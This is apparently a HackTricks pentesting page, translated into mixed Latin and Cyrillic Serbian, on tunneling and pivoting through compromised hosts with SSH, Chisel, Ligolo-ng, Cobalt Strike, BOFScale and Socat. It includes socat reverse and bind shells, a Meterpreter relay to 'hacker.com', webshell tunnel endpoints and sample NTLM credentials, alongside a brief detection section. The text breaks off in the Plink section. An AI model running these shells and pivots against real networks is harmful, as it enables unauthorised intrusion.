# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Tunelovanje i prosleđivanje portova

{{#include ../banners/hacktricks-training.md}}

Da biste javni relej koristili za objavljivanje lokalne HTTP ili TCP usluge, pogledajte [izlaganje lokalnih usluga internetu](expose-local-to-the-internet.md). Ovo poglavlje obrađuje prosleđivanje i pivotiranje između hostova.

## <span class="translation-source-anchor" id="nmap-tip"></span>Nmap savet

> [!WARNING]
> Podrška za proksi u Nmap-u ograničena je na TCP veze i ne utiče na ping, skeniranje portova ni otkrivanje operativnog sistema. Kada se skener nalazi iza SOCKS proksija, **isključite otkrivanje hostova** (`-Pn`) i koristite **TCP connect skeniranje** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Domaćin -> Skok -> InternaA -> InternaB**

Poslednja komanda koristi opcije `-u` i `-i` alata Evil-WinRM za identifikaciju naloga i WinRM hosta; podrazumevani WinRM port je 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH može da prosleđuje X11 veze, proizvoljne TCP portove i sokete Unix domena kroz svoj šifrovani kanal.<sup>[[6]](#references)</sup>

Grafička SSH veza (X)

`-Y` omogućava prosleđivanje pouzdanog X11 saobraćaja, a `-C` zahteva kompresiju prosleđenih podataka.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>Udaljeni Port2Port

Otvori novi port na SSH serveru --> drugi port

Udaljeno prosleđivanje (`-R`) osluškuje na SSH serveru i povezuje se sa lokalnom stranom; eksplicitna adresa za vezivanje određuje koji interfejsi mogu da pristupe tom portu za osluškivanje.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Lokalni port --> kompromitovani host (SSH) --> Third_box:Port

Lokalno prosleđivanje (`-L`) osluškuje na klijentu i povezuje se sa odredištem sa strane SSH servera.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Port ka mreži hosta (proxychains)

Lokalni port --> kompromitovani host (SSH) --> bilo gde

Dinamičko prosleđivanje (`-D`) kreira lokalni SOCKS4/SOCKS5 port za osluškivanje, čije se veze uspostavljaju sa udaljene strane.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>Višestruki skokovi uz ProxyJump

`-J`/`ProxyJump` povezuje se sa ciljem preko jednog ili više jump hostova razdvojenih zarezima. Opcije prosleđivanja i dalje pripadaju konačnoj SSH vezi, pa se odredišta u nastavku SOCKS portom za osluškivanje otvaraju sa hosta `internal-target`, a ne sa prvog bastiona. Tako se izbegava prijavljivanje na posrednički host i pokretanje drugog SSH klijenta na njemu.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Opcije specifične za hostove-posrednike treba smestiti u `~/.ssh/config`; konfiguracija iz komandne linije namenjena odredištu ne primenjuje se automatski na posredničke hostove.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Prosleđivanje portova unazad

Ovo je korisno za dobijanje obrnutih školjki sa internih hostova preko DMZ-a do vašeg hosta:

Postavka `GatewayPorts` na serveru određuje da li udaljeno prosleđivanje može da se veže izvan loopback interfejsa; podrazumevana vrednost je `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>VPN tunel

Ovaj primer zasnovan na root nalogu kreira tunelske uređaje na oba hosta. Server mora da dozvoli prosleđivanje tun saobraćaja, a izabrani nalog mora da ima pristup tun uređaju; `PermitRootLogin yes` je jedan od načina da se ovde koristi nalog `root`.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Omogućite prosleđivanje na strani servera

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Postavite novu rutu na strani klijenta

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Bezbednost – Terrapin napad (CVE-2023-48795)**  
> OpenSSH 9.6 je dodao proširenje strict-KEX kao zaštitu od Terrapin napada na integritet u ranoj fazi transporta. Ažurirajte obe strane kad god je moguće, a za starije implementacije sledite smernice proizvođača umesto da pretpostavite da je prosleđeni kanal zaštićen samo na osnovu verzije.<sup>[[8]](#references)</sup>

## SSHUTTLE

Možete da **tunelujete** sav **saobraćaj** do **podmreže** preko hosta koristeći **ssh** .\
Na primer, prosleđivanje celokupnog saobraćaja namenjenog za 10.10.10.0/24

`sshuttle` omogućava transparentno proksi prosleđivanje preko SSH-a i podržava izbor podmreža i prilagođene SSH komande, kao što je prikazano u nastavku.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Povezivanje pomoću privatnog ključa

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Metasploitov `portfwd` podržava lokalno i udaljeno prosleđivanje, dok je njegov SOCKS proksi modul namenjen radu sa rutama sesije ili sa `autoroute`; u ovim primerima podrazumevano osluškuje na portu 1080.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Lokalni port --> Kompromitovani host (aktivna sesija) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Još jedan način:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Beacon u okviru Cobalt Strike-a može da prosleđuje SOCKS4a/SOCKS5 veze preko Beacon-a; `rportfwd` se vezuje na kompromitovanom hostu, dok `rportfwd_local` pokreće vezu ka odredištu sa Cobalt Strike klijenta.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>SOCKS прокси

Отворите порт на Team Server-у на интерфејсима који треба да усмеравају саобраћај кроз Beacon.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> У овом случају, **порт се отвара на хосту Beacon-а**, а не на Team Server-у, и саобраћај се шаље на Team Server, а одатле на назначени хост:порт.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

У упутству за обрнуто прослеђивање портова наведено је следеће понашање:<sup>[[14]](#references)</sup>

- Обрнуто прослеђивање портова у Beacon-у осмишљено је да **тунелује саобраћај до Team Server-а, а не да га прослеђује између појединачних машина**.
- Саобраћај се **тунелује унутар C2 саобраћаја Beacon-а**, укључујући и P2P везе.
- Високи портови обично заобилазе ограничења за привилеговане портове, али и даље важе правила циљног оперативног система и ограничења постојећих слушалаца.

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Port локално

> [!WARNING]
> У овом случају, **порт се отвара на хосту Beacon-а**, а не на Team Server-у, а **саобраћај се шаље Cobalt Strike клијенту** (не Team Server-у), па одатле на назначени хост:порт.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>Кориснички мрежни слој Yggdrasil-а са yggstack-ом

[Yggstack](https://github.com/yggdrasil-network/yggstack) се повезује на шифровану IPv6 мрежу Yggdrasil-а без TUN интерфејса или администраторских привилегија. Омогућава локални SOCKS5 слушалац за везе ка мрежном слоју и прослеђивање TCP саобраћаја у оба смера.<sup>[[64]](#references)</sup> Pivot мора да може да приступи конфигурисаном вршњаку, а крајња тачка оператера такође мора да се придружи мрежи како би могла да приступи својој адреси у мрежном слоју.<sup>[[65]](#references)</sup>

Генеришите конфигурацију и додајте URI доступног вршњака у одељак `Peers`, а затим изаберите режим SOCKS слушаоца или излагања удаљеног порта.<sup>[[64]](#references)[[65]](#references)</sup> Овај други излаже услугу везану за `127.0.0.1:8080` на порту `18080` адресе чвора у мрежи Yggdrasil, а не на обичном интернету. На јавној мрежи, други чворови мрежног слоја могу да приступе изложеној услузи, па веза са вршњаком не представља границу контроле приступа.<sup>[[64]](#references)[[66]](#references)</sup> Команде у наставку су алтернативна покретања истог чвора.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Go агент може да угради кориснички стек уместо да покреће засебан процес `yggstack`. ESET је документовао имплементацију која је при сваком покретању генерисала нови Ed25519 идентитет, мењајући IPv6 адресу у мрежном слоју, и постављала празан `NodeInfo` као и `NodeInfoPrivacy` како би ограничила објављивање метаподатака чвора. Комуницирала је са HTTPS крајњом тачком унутар мреже и могла је да изложи локални TCP слушалац преко своје адресе у мрежном слоју.<sup>[[64]](#references)[[67]](#references)</sup>

Мрежни слој може да прикрије крајње одредиште од уобичајеног увида у излазни саобраћај, али не и везе са вршњацима или изворну IP адресу видљиву директним вршњацима. Yggdrasil не обезбеђује анонимност.<sup>[[66]](#references)[[67]](#references)</sup> Погледајте [мрежну приватност и анонимно повезивање](../privacy/network-privacy-and-anonymous-connectivity.md) за разлику између шифрованог преноса и анонимности.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: прослеђивање TCP саобраћаја без налога у корисничком простору

Tailcat користи Tailscale-ов WireGuard/NAT-пролазни/DERP план за пренос података без контролног плана Tailscale-а. За то нису потребни ни Tailscale налог ни администраторска овлашћења, а не инсталирају се руте на хосту нити се мења DNS. За разлику од [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) или [BOFScale tailnet-а унутар процеса](#bofscale---cdn-fronted-in-process-tailnet), сервер дели *tailcat адресу* ван канала. Клијент користи ту адресу да приступи порту који опслужује удаљени чвор.<sup>[[62]](#references)</sup>

За TCP услугу која већ ослушкује на порту `4444` на удаљеном чвору, тамо покрените `serve` и проследите адресу коју испише команди `forward` на клијенту. Друга команда подразумевано везује `127.0.0.1:18080`, тако да локални процес који подржава само обичне TCP сокете може да се повеже на тај loopback порт, док Tailcat преноси његов саобраћај до удаљеног порта `4444`.<sup>[[62]](#references)</sup> Бројеви портова нису посебни за Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

Адреса садржи јавни WireGuard кључ сервера и, подразумевано у тренутним издањима, унапред дељени кључ. Третирајте је као акредитив: сервер без ограничења прихвата равноправни чвор који зна адресу. Привремена адреса престаје да ради када се сервер угаси. Сачувани кључ `default` омогућава да обичан `serve` поново користи стабилну адресу при наредним покретањима, зато проверите поруку при покретању и ограничите клијенте помоћу `serve --allow` ако би адреса могла да буде изложена.<sup>[[62]](#references)</sup>

Везе могу да користе директну UDP путању или DERP релеј. Тиме се избегава потреба за наменским C2 доменом, али се мрежна активност не чини невидљивом.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale — tailnet унутар процеса, усмерен преко CDN-а

[BOFScale](https://github.com/NetSPI/BOFscale) покреће измењени Tailscale overlay унутар Windows C2 импланта, без инсталирања TUN управљачког програма или услуге. Његове три компоненте су асинхрони CGo `c-shared` `tailscaled` BOF-PE, мали C++ BOF-PE који комуницира са локалним API-јем и асинхрони `socksportfwd` мост за TCP ка SOCKS5.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>TS2021 и DERP компатибилни са CDN-ом

Tailscale обично користи власничка HTTP унапређења везе за контролни канал TS2021 заснован на Noise-у и DERP релеј. BOFScale задржава те токове бајтова, али их преноси преко WebSocket-а према RFC 6455, користећи `Sec-WebSocket-Protocol: ts2021` или `derp`, тако да Headscale/DERP извор под контролом оператора може да буде иза CDN-а који прихвата само стандардна WebSocket унапређења везе. Закрпљени клијент поново покушава TS2021 преко WebSocket-а након HTTP грешке `500`, поново покушава DERP након HTTP грешке `426` и подешава DERP WebSocket бирач везе да поштује конфигурацију проксија хоста; BOF поставља `TS_DEBUG_DERP_WS_CLIENT=1` да прескочи први покушај за који се зна да не успева.<sup>[[53]](#references)[[54]](#references)</sup>

CDN и прокси извора морају да сачувају WebSocket унапређења везе за `/ts2021` и `/derp`, да прослеђују `/key` као обичан HTTP и да онемогуће интерна временска ограничења читања/писања, јер релејне сесије могу остати отворене неограничено. Испоручена Headscale конфигурација омогућава `verify_clients`, објављује само уграђену DERP мапу оператора и оставља `derp.urls` празним како би се спречило пребацивање на Tailscale релеје.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>Демон унутар процеса и контрола преко именоване цеви

Ако се не наведе другачије, улазна тачка BOF-а покреће `tailscaled` са `-tun=userspace-networking`, `-state mem:` и `-no-logs-no-support`, а затим креира цев именовану UUID-ом. Преусмерава Go stdout/stderr кроз OS цев до Beacon API-ја за излаз, тако да цео демон и Go окружење за извршавање остају у меморији, али се стање и евиденције не уписују у Tailscale директоријум.<sup>[[53]](#references)[[54]](#references)</sup>

Лагани клијент репродукује Tailscale-ов локални API преко HTTP/1.0, путем те цеви. Отвара цевовод са `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` јер демонски слој `safesocket` имитира клијента цевовода, шаље `Tailscale-Cap: 125` и мапира локални API на `up`, `down`, `status`, оглашавање рута и операције гашења.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Немојте да уклањате ручно мапирани Go BOF-PE након што затражите од демона да се угаси: рутине Go окружења и сакупљача смећа могу наставити да се извршавају из меморије коју учитавач уклања. Покрените `tailscaled` у наменском процесу за једнократну употребу и прекините тај процес ради коначног чишћења.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Прослеђивање саобраћаја који потиче са хоста преко SOCKS5 у корисничком простору

Долазне везе tailnet-а и оглашене руте подмреже функционишу унутар мрежног стека у корисничком простору, али уобичајени процеси на компромитованом хосту немају OS руту до преклопне мреже. Зато `socksportfwd` ослушкује TCP порт доступан жртви, успоставља SOCKS5 везу без аутентификације (`NO AUTH`) са демонским ослушкивачем `0.0.0.0:1080`, шаље захтев `CONNECT` за одредиште у tailnet-у и асинхроно прослеђује саобраћај у оба смера. Када је одредиште MagicDNS име, користи `ATYP_DOMAIN`, па `tailscaled` разрешава име без откривања Windows разрешивачу.<sup>[[53]](#references)[[54]](#references)</sup>

У наставку је приказан минимални ток рада оператера; и чвор оператера и имплант морају да користе закрпљене бинарне датотеке јер стандардни Tailscale не може да ради кроз овај CDN дизајн.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

Локално прослеђивање може да раздвоји привидни ослушкивач за аутентификацију од алатке за прослеђивање: приморати машину да се аутентификује на порту компромитованог хоста који је у стању ослушкивања, проследити везу кроз tailnet до алатке `ntlmrelayx`, а затим је проследити даље до AD CS, LDAP-а, HTTP-а, SMB-а или другог компатибилног одредишта. Погледајте [WebDAV NTLM принуда на аутентификацију](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) и [ESC8 прослеђивање до AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) за кораке специфичне за рањивост; BOFScale служи само за пренос.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Otkrivanje

Тражите комбинацију, а не један слаб показатељ: Go окружење у процесу који обично није заснован на Go-у, UUID цевовод са попустљивим SDDL-ом `D:(A;;GA;;;WD)`, неочекивани SOCKS ослушкивач на `0.0.0.0:1080` и дуготрајне TLS WebSocket везе ка CDN адресама. При TLS инспекцији означите `Sec-WebSocket-Protocol: derp` или `ts2021` када процес који их поседује није овлашћени сервис `tailscaled`. Правила `bofscale.yar` у репозиторијуму садрже меморијске потписе за све три BOF-PE компоненте.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

Пројекат обезбеђује крајње тачке тунела као што су `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` и `tunnel.php`; отпремите једну од подржаних крајњих тачака пре покретања локалног проксија.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Можете да га преузмете са странице издања пројекта [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Chisel преноси TCP/UDP саобраћај преко HTTP-а користећи везу заштићену SSH-ом; користите компатибилне верзије клијента и сервера и проверите синтаксу команди изабраног издања.<sup>[[16]](#references)</sup>

### socks

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Прослеђивање портова

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) преноси статичко или динамичко прослеђивање преко WebSocket-а, HTTP/2 или WebTransport-а (HTTP/3 преко QUIC-а). Тренутне верзије подржавају TCP, UDP, Unix сокете, stdio, SOCKS5, HTTP проксирање и Linux слушаоце за транспарентни прокси у режимима прослеђивања и обрнутог тунела.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>Обрнути SOCKS5 pivot

Покрените сервер на нападачкој машини, а затим подесите pivot да се повеже споља помоћу `-R`. У овом смеру SOCKS5 слушалац се креира на **серверу** , док тражене везе потичу са мреже **клијента/pivot-а** .<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Обрнуто статичко прослеђивање користи исти смер. На пример, следећа команда излаже `10.10.10.20:445`, доступан преко pivot-а, на loopback порту нападачке машине `8445`:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Детаљи о излазном саобраћају и транспорту

- Додајте `-p http://user:pass@proxy:8080` клијенту да бисте прошли кроз експлицитни HTTP прокси. У клијентима као што је `curl` користите `socks5h://127.0.0.1:1080` (или омогућите DNS преко проксија у апликацији) како би се интерна имена разрешавала изван тунела, уместо да буду откривена локалном DNS разрешивачу.<sup>[[52]](#references)</sup>
- `wss://` бира WebSocket заштићен TLS-ом. Клијент са `https://` бира HTTP/2, али баферовање или конверзија у HTTP/1 на обрнутим проксијима/CDN-овима често прекида двосмерни ток; приликом тестирања овог режима изложите wstunnel сервер директно.<sup>[[52]](#references)</sup>
- `wts://` бира WebTransport преко QUIC-а. Покрените сервер са `--enable-webtransport` (или URL-ом за слушање `wts://`) и дозволите UDP саобраћај на порту за слушање. Овај режим не може да пролази кроз уобичајени HTTP прокси `CONNECT`, јер тај прокси преноси TCP.<sup>[[52]](#references)</sup>

> [!WARNING]
> Пројекат upstream упозорава да уграђени самопотписани сертификат не треба сматрати заштитом приватности. Предност дајте важећем прилагођеном сертификату уз `--tls-verify-certificate` (или mTLS), држите прокси слушаоце на loopback адреси осим ако је удаљени приступ намерно омогућен, и тунелујте већ безбедне протоколе када је поверљивост важна.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

У кратком упутству за Ligolo-ng описани су TUN интерфејс на проксију, провера отиска сертификата агента и подешавање рута за тунеловану мрежу.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Тунеловање

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Везивање агента и ослушкивање

Ligolo-ng може да дода слушаоце на агенту који прослеђују саобраћај на адресу на страни проксија, а његов резервисани опсег `240.0.0.0/4` може да се рутира ради приступа услугама доступним само агенту.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Приступ локалним портовима агента

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot покреће обрнути тунел са компромитоване машине и излаже SOCKS4 прокси на loopback адреси нападачке машине; његов README такође описује акредитиве и опције за хеш NTLM проксија.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Пивотирање кроз **NTLM прокси**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat комбинује типове адреса као што су `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` и `PROXY`; примери у наставку комбинују те документоване крајње тачке.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>Šel za povezivanje

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Obrnuti shell

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Port2Port preko socks-a

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>Meterpreter preko SSL Socat-a

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Možete proći kroz **neautentifikovani proksi** koristeći dokumentovani tip adrese `PROXY` u programu socat, tako što ćete u konzoli žrtve umesto prethodne izvršiti ovu naredbu.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>SSL Socat tunel

**/bin/sh konzola**

Napravite sertifikate na obe strane: klijentu i serveru

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>Udaljeni Port2Port

Povežite lokalni SSH port (22) sa portom 443 na računaru napadača

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink je PuTTY-jev alat za povezivanje iz komandne linije, sa opcijama za SSH prosleđivanje sličnim onima u komandi `ssh`.<sup>[[22]](#references)</sup>

Za SSH port koristite veliko slovo `-P`. Opcija `-pw` zadržana je radi kompatibilnosti, ali otkriva lozinku na listi procesa; kad god je moguće, prednost dajte autentifikaciji ključem ili opciji `-pwfile`.<sup>[[22]](#references)[[23]](#references)</sup>

